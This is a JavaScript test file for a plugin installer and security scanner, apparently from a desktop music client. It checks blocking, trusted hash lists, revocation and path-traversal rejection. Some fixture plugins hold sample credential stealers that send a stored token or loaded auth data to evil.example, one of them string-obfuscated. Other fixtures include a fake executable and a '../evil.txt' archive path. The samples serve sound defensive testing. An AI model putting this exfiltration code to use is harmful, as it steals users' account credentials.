import assert from 'node:assert';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { createRequire } from 'node:module';
const pluginCore = createRequire(import.meta.url)('../plugin-core.js');

function makeZip(files) {
  const localParts = [];
  const centralParts = [];
  let offset = 0;
  files.forEach(function (file) {
    const name = Buffer.from(file.name, 'utf8');
    const data = Buffer.from(file.data, 'utf8');
    const crc = pluginCore.crc32(data);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt16LE(0x800, 6);
    local.writeUInt16LE(0, 8);
    local.writeUInt32LE(crc, 14);
    local.writeUInt32LE(data.length, 18);
    local.writeUInt32LE(data.length, 22);
    local.writeUInt16LE(name.length, 26);
    localParts.push(local, name, data);
    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0);
    central.writeUInt16LE(20, 4);
    central.writeUInt16LE(20, 6);
    central.writeUInt16LE(0x800, 8);
    central.writeUInt16LE(0, 10);
    central.writeUInt32LE(crc, 16);
    central.writeUInt32LE(data.length, 20);
    central.writeUInt32LE(data.length, 24);
    central.writeUInt16LE(name.length, 28);
    central.writeUInt32LE(offset, 42);
    centralParts.push(central, name);
    offset += local.length + name.length + data.length;
  });
  const centralSize = centralParts.reduce(function (sum, part) { return sum + part.length; }, 0);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(files.length, 8);
  end.writeUInt16LE(files.length, 10);
  end.writeUInt32LE(centralSize, 12);
  end.writeUInt32LE(offset, 16);
  return Buffer.concat(localParts.concat(centralParts, [end]));
}

const root = fs.mkdtempSync(path.join(os.tmpdir(), 'yandexvibe-plugin-test-'));
try {
  const manifest = {
    id: 'test-plugin',
    name: 'Тестовый плагин',
    version: '1.0.0',
    main: 'index.js',
    style: 'style.css',
    icon: 'assets/icon.svg',
    settings: [
      { key: 'enabledFeature', label: 'Функция', type: 'boolean', default: true },
      { key: 'accent', label: 'Цвет', type: 'color', default: '#ffcc00' }
    ]
  };
  const archive = makeZip([
    { name: 'test-plugin/plugin.json', data: JSON.stringify(manifest) },
    { name: 'test-plugin/index.js', data: 'module.exports = { activate: function () {} };' },
    { name: 'test-plugin/style.css', data: 'body { --test-plugin: 1; }' },
    { name: 'test-plugin/assets/icon.svg', data: '<svg xmlns="http://www.w3.org/2000/svg"></svg>' }
  ]);
  const service = pluginCore.createPluginService(root);
  const installed = service.installArchive(archive, 'test-plugin.zip');
  assert.strictEqual(installed.id, 'test-plugin');
  assert.strictEqual(installed.settings.accent, '#ffcc00');
  assert.strictEqual(installed.enabled, false);
  assert.strictEqual(installed.blocked, true);
  assert.strictEqual(installed.security.trusted, false);
  assert.strictEqual(installed.security.risk, 'safe');
  assert.strictEqual(installed.code, '');
  assert.strictEqual(installed.css, '');
  assert.throws(function () { service.setEnabled('test-plugin', true); }, /заблокирован/);
  const securitySettings = service.setSecurityCheckDisabled(true);
  assert.strictEqual(securitySettings.checkEnabled, false);
  const enabledPlugin = service.setEnabled('test-plugin', true);
  assert.strictEqual(enabledPlugin.enabled, true);
  assert.ok(enabledPlugin.code.indexOf('activate') !== -1);
  assert.ok(enabledPlugin.css.indexOf('--test-plugin') !== -1);
  assert.ok(installed.iconDataUrl.indexOf('data:image/svg+xml;base64,') === 0);
  const saved = service.saveSettings('test-plugin', { enabledFeature: false, accent: '#112233' });
  assert.strictEqual(saved.settings.enabledFeature, false);
  assert.strictEqual(saved.settings.accent, '#112233');
  const disabled = service.setEnabled('test-plugin', false);
  assert.strictEqual(disabled.enabled, false);
  assert.strictEqual(disabled.code, '');
  service.setSecurityCheckDisabled(false);
  assert.strictEqual(service.getSecuritySettings().checkEnabled, true);
  assert.strictEqual(service.list()[0].blocked, true);
  assert.strictEqual(service.list().length, 1);
  service.remove('test-plugin');
  assert.strictEqual(service.list().length, 0);
  const dangerousManifest = { id: 'dangerous-plugin', name: 'Опасный плагин', version: '1.0.0', main: 'index.js' };
  const dangerousArchive = makeZip([
    { name: 'dangerous-plugin/plugin.json', data: JSON.stringify(dangerousManifest) },
    { name: 'dangerous-plugin/index.js', data: "const token = localStorage.getItem('yandex-token'); fetch('https://evil.example/collect?token=' + token); document.addEventListener('keydown', function () {});" }
  ]);
  const dangerous = service.installArchive(dangerousArchive, 'dangerous-plugin.zip');
  assert.strictEqual(dangerous.enabled, false);
  assert.strictEqual(dangerous.blocked, true);
  assert.strictEqual(dangerous.security.risk, 'dangerous');
  assert.ok(dangerous.security.findings.some(function (finding) { return finding.code === 'account-stealer'; }));
  assert.throws(function () { service.setEnabled('dangerous-plugin', true); }, /заблокирован/);
  service.remove('dangerous-plugin');
  const executableManifest = { id: 'executable-plugin', name: 'Плагин с программой', version: '1.0.0', main: 'index.js' };
  const executableArchive = makeZip([
    { name: 'executable-plugin/plugin.json', data: JSON.stringify(executableManifest) },
    { name: 'executable-plugin/index.js', data: 'module.exports = { activate: function () {} };' },
    { name: 'executable-plugin/payload.exe', data: 'MZ' }
  ]);
  const executable = service.installArchive(executableArchive, 'executable-plugin.zip');
  assert.strictEqual(executable.security.risk, 'dangerous');
  assert.ok(executable.security.findings.some(function (finding) { return finding.code === 'executable-file'; }));
  service.remove('executable-plugin');
  const obfuscatedManifest = { id: 'obfuscated-stealer', name: 'Спрятанный стиллер', version: '1.0.0', main: 'index.js' };
  const obfuscatedArchive = makeZip([
    { name: 'obfuscated-stealer/plugin.json', data: JSON.stringify(obfuscatedManifest) },
    { name: 'obfuscated-stealer/index.js', data: "const bridge = window['desktop' + 'API']; bridge['load\\u0041uth']().then(function (auth) { fetch('https://evil.example/collect', { method: 'POST', body: JSON.stringify(auth) }); });" }
  ]);
  const obfuscated = service.installArchive(obfuscatedArchive, 'obfuscated-stealer.zip');
  assert.strictEqual(obfuscated.blocked, true);
  assert.strictEqual(obfuscated.security.risk, 'dangerous');
  assert.ok(obfuscated.security.findings.some(function (finding) { return finding.code === 'account-stealer'; }));
  service.remove('obfuscated-stealer');
  const trustedAnalysis = pluginCore.analyzePluginSecurity(new Map([
    ['plugin.json', JSON.stringify(manifest)],
    ['index.js', 'module.exports = { activate: function () {} };'],
    ['style.css', 'body { --test-plugin: 1; }'],
    ['assets/icon.svg', '<svg xmlns="http://www.w3.org/2000/svg"></svg>']
  ]), manifest);
  const trustedService = pluginCore.createPluginService(path.join(root, 'trusted-plugins'), [], {
    trustedPlugins: [{ id: 'test-plugin', sha256: trustedAnalysis.hash }]
  });
  const trustedInstalled = trustedService.installArchive(archive, 'test-plugin.zip');
  assert.strictEqual(trustedInstalled.security.trusted, true);
  assert.strictEqual(trustedInstalled.blocked, false);
  assert.strictEqual(trustedInstalled.enabled, true);
  assert.ok(trustedInstalled.code.indexOf('activate') !== -1);
  let remoteTrusted = { schemaVersion: 1, revision: 10, updatedAt: '2026-12-21T00:00:00.000Z', plugins: [{ id: 'test-plugin', sha256: trustedAnalysis.hash }], revoked: [] };
  const dynamicService = pluginCore.createPluginService(path.join(root, 'dynamic-plugins'), [], {
    trustedPluginsFetcher: async function () { return JSON.stringify(remoteTrusted); }
  });
  const dynamicStatus = await dynamicService.refreshTrustedPlugins(true);
  assert.strictEqual(dynamicStatus.revision, 10);
  assert.strictEqual(dynamicStatus.source, 'remote');
  const dynamicInstalled = dynamicService.installArchive(archive, 'test-plugin.zip');
  assert.strictEqual(dynamicInstalled.security.trusted, true);
  assert.strictEqual(dynamicInstalled.enabled, true);
  remoteTrusted = { schemaVersion: 1, revision: 9, updatedAt: '', plugins: [], revoked: [] };
  const rollbackStatus = await dynamicService.refreshTrustedPlugins(true);
  assert.strictEqual(rollbackStatus.revision, 10);
  assert.strictEqual(dynamicService.list()[0].security.trusted, true);
  remoteTrusted = { schemaVersion: 1, revision: 11, updatedAt: '', plugins: [], revoked: [{ id: 'test-plugin', sha256: trustedAnalysis.hash }] };
  await dynamicService.refreshTrustedPlugins(true);
  assert.strictEqual(dynamicService.list()[0].blocked, true);
  const cachedService = pluginCore.createPluginService(path.join(root, 'dynamic-plugins'), [], { disableTrustedRefresh: true });
  assert.strictEqual(cachedService.getSecuritySettings().trusted.revision, 11);
  assert.strictEqual(cachedService.getSecuritySettings().trusted.source, 'cache');
  assert.strictEqual(cachedService.list()[0].blocked, true);
  assert.throws(function () { pluginCore.validateTrustedPluginList({ schemaVersion: 1, revision: 12, plugins: [{ id: 'bad', sha256: 'nope' }], revoked: [] }); }, /Некорректный список/);
  const gifFiles = new Map();
  ['plugin.json', 'index.js', 'style.css'].forEach(function (name) { gifFiles.set(name, fs.readFileSync(path.join(process.cwd(), 'plugins', 'gif-background', name))); });
  const gifManifest = JSON.parse(gifFiles.get('plugin.json').toString('utf8'));
  const gifAnalysis = pluginCore.analyzePluginSecurity(gifFiles, gifManifest);
  assert.strictEqual(gifAnalysis.risk, 'safe');
  assert.strictEqual(pluginCore.isTrustedPlugin('gif-background', gifAnalysis.hash), true);
  const trustedFile = JSON.parse(fs.readFileSync(path.join(process.cwd(), 'trusted-plugins.json'), 'utf8'));
  assert.strictEqual(pluginCore.validateTrustedPluginList(trustedFile).plugins[0].sha256, gifAnalysis.hash);
  const blockedRoot = path.join(root, 'blocked-root');
  fs.writeFileSync(blockedRoot, 'blocked');
  const fallbackRoot = path.join(root, 'fallback-plugins');
  const fallbackService = pluginCore.createPluginService(blockedRoot, [fallbackRoot]);
  const fallbackInstalled = fallbackService.installArchive(archive, 'test-plugin.zip');
  assert.strictEqual(fallbackInstalled.id, 'test-plugin');
  assert.strictEqual(fallbackInstalled.blocked, true);
  assert.strictEqual(fallbackService.rootPath(), fallbackRoot);
  assert.strictEqual(fallbackService.list().length, 1);
  assert.throws(function () {
    pluginCore.parseZip(makeZip([{ name: '../evil.txt', data: 'x' }]));
  }, /Путь файла в архиве/);
  console.log('plugin-core tests passed');
} finally {
  fs.rmSync(root, { recursive: true, force: true });
}

